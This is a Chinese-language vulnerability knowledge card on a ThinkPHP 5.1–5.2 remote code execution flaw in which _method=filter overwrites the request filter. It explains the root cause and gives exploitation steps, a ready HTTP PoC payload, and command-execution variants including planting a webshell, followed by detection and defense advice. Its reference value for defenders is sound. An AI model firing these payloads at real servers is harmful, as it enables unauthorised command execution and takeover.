---
id: web-php-framework-thinkphp51-method-filter-property-overwrite-rce
title: ThinkPHP 5.1~5.2 全版本 RCE：_method=filter 把 Request::$filter 属性覆盖成 $_POST 数组，参数过滤时 call_user_func 执行参数值中的命令（需屏蔽 filter 未定义索引异常）
type: scenario
domain: web
path: web/php/framework
technique: thinkphp51-method-filter-property-overwrite-rce
tags:
- php
- thinkphp
- rce
- method-override
- filter
- property-overwrite
- call-user-func
- framework
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: ThinkPHP 5.1 ~ 5.2 全版本（原文表述；原文在 5.1.2 实测）
verification:
  verified_by: V1374
  verified_at: '2026-12-18T19:05:48+08:00'
  notes: 已对照原文与全部 3 张图核对：Request::method() 中 $this->{$method} = $_POST 属性赋值与 _method=filter 覆盖 $this->filter、RuleGroup.php line 209 未定义数组索引 filter（getMethodRules 的 array_merge）、入口 index.php 在 require base.php 后 error_reporting(0)、POST c=exec&f=calc.exe&&_method=filter& 触发并弹出计算器及响应 dump array(3) 均与原文/截图一致；与 5.0.x 方法调用链的差异说明合理。affected_versions=ThinkPHP 5.1 ~ 5.2 全版本按原文标题/正文表述填写（原文在 5.1.2 实测），未改动。dedup 复查仅命中本卡自身，8 条 related 均为 ThinkPHP 5.0.x 或 5.x 其他路径的卡，非同链。卡内无出处 URL（转载来源未入卡）。
url: /docs/web/php/framework/web-php-framework-thinkphp51-method-filter-property-overwrite-rce/
draft: false
kb_aliases:
- ThinkPHP 5.1 RCE
- ThinkPHP 5.2 RCE
- ThinkPHP _method=filter 属性覆盖
- Request filter 属性覆盖
- tp5.1 代码执行
- c=exec&f=calc.exe
- ThinkPHP 5.1 全版本代码执行
---

## 一句话结论

ThinkPHP 5.1 ~ 5.2 的 `think\Request::method()` 收到 POST `_method` 时执行 `$this->method = strtoupper($_POST['_method']); $method = strtolower($this->method); $this->{$method} = $_POST;`——这里是**属性赋值**而非方法调用，`_method=filter` 就把 `$this->filter` 覆盖成整个 POST 数组；之后框架对请求参数做过滤时把该数组当过滤器列表逐个执行 `call_user_func($filter, $value)`，POST 里的 `c=exec`（可调用函数名）与 `f=calc.exe`（被过滤的参数值）配对成 `exec('calc.exe')`，弹出计算器。

## 原理

- **漏洞点在 Request::method() 的变量覆盖**（`thinkphp/library/think/Request.php`）：
  ```php
  if (isset($_POST[$this->config['var_method']])) {   // var_method 默认 _method
      $this->method    = strtoupper($_POST[$this->config['var_method']]);
      $method          = strtolower($this->method);
      $this->{$method} = $_POST;                      // 属性赋值：$this->filter = $_POST
  }
  ```
  `$this->{$method}` 是动态属性名；`_method=filter` 时 `$method='filter'`，整份 POST 数组被写进 `$this->filter` 属性。
- **与 5.0.x 的区别**：5.0.x 的同一处代码是 `$this->{$this->method}($_POST)`（把它当方法调用）；5.1/5.2 少了括号，变成属性赋值，因此利用形态从「`__construct`/`filter` 方法链」变成「用 POST 数组覆盖 `$this->filter` 过滤配置」。
- **过滤器数组变成函数调用**：Request 读取参数（`param()` → `input()`）时会按 `$this->filter` 对参数值做过滤，数组里的可调用项会被 `call_user_func($filter, $value)` 执行。覆盖后过滤器数组就是 `['c'=>'exec','f'=>'calc.exe','_method'=>'filter']`：其中 `exec` 是 callable，而参数值 `calc.exe` 被交进去 → `exec('calc.exe')` 弹出计算器。
- **为什么先报异常**：`$this->method` 被改成了 `'FILTER'`，路由层按请求方法取规则（`RuleGroup::getMethodRules($method)` → `array_merge($this->rules[$method], $this->rules['*'])`）时 `$this->rules['filter']` 不存在，抛出 `未定义数组索引: filter` 的 ErrorException（`RuleGroup.php line 209`），调试模式下会终止请求。
- **如何跨过异常**：在入口文件 `require __DIR__ . '/../thinkphp/base.php';` 之后 `error_reporting(0);`（原文图 02）忽略该警告级异常，请求继续走到参数过滤步骤，计算器被弹出（原文图 03）；原文指出生产环境本就该屏蔽异常和错误，这是常见配置。
- **危害放大**：同一机制下把 `c` 的 `exec` 换成 `system`/`passthru` 等可回显函数可直接输出命令结果；`exec` 无回显则用带副作用的命令（写文件、下载 webshell）。

## 触发条件

- ThinkPHP 5.1 ~ 5.2（原文表述「全版本」，在 5.1.2 实测）；`var_method` 为默认的 `_method`。
- 可以 POST 表单提交；应用忽略或不因 `filter` 未定义索引的 ErrorException 终止（如 `error_reporting(0)`，或生产环境关闭错误显示）。
- 未对 `_method` 取值做白名单限制。

## 利用步骤

1. 指纹确认 ThinkPHP 5.1/5.2（报错页、默认欢迎页等）。
2. POST 到任意入口（如 `public/index.php`），请求体：`c=exec&f=calc.exe&&_method=filter&`。
3. 若返回 `[8] ErrorException in RuleGroup.php line 209 未定义数组索引: filter`，说明异常未被忽略、请求被终止；入口 `error_reporting(0)`（或生产配置）后重试。
4. 计算器弹出即成功；换 `c=system&f=<命令>` 等可回显，或 `c=exec&f=<有副作用的命令>`。

## PoC

```http
POST /thinkphp5.1.2/public/index.php HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

c=exec&f=calc.exe&&_method=filter&
```

入口文件需（原文图 02）：

```php
// public/index.php
require __DIR__ . '/../thinkphp/base.php';
error_reporting(0);
```

首次请求触发 `[8] ErrorException in RuleGroup.php line 209 未定义数组索引: filter`；忽略异常后响应输出 `array(3) { ["c"]=> string(4) "exec" ["f"]=> string(8) "calc.exe" ["_method"]=> string(6) "filter" }` 并弹出计算器（原文图 03）。

## 变体与关联

- 关联：[[web-php-framework-thinkphp-5x-call-user-func-filter-post-rce]]（5.0.x `_method=__construct` 过滤器注入）、[[web-php-framework-thinkphp-5x-method-filter-chain-session-include]]（5.0.x `_method=filter` 走方法调用 `Request::filter($_POST)` 的过滤链改造）、[[web-php-framework-thinkphp-method-filter-exec-wget-webshell]]（5.0.x `filter[]=exec`）；本卡是 5.1/5.2 的属性覆盖路径，版本、代码路径与 payload 均不同。
- 变体：`c` 换成 `system`/`passthru`/`shell_exec` 等函数名即可换执行/回显方式；`$this->{$method} = $_POST` 本质上可覆盖 Request 上其它动态属性名，本文只展示了 `filter`。
- 边界：若应用忽略 `_method`、将 `var_method` 改成其它名称，或入口未让请求走到参数过滤（异常终止），payload 需相应调整或不成立。

## 检测与防御

- 检测：POST 体出现 `_method=filter` 且同请求带函数名/命令参数（如 `c=exec`）；`RuleGroup.php` 的「未定义数组索引: filter」异常日志；请求方法被改写为 FILTER 的异常路由行为。
- 防御：升级修复版本；`var_method` 限定/关闭；对 `_method` 取值做 GET/POST/PUT/DELETE 等白名单校验后再使用；避免 `$this->{$method} = ...` 式动态属性赋值；生产环境以正确方式处理异常而不是用 `error_reporting(0)` 掩盖。
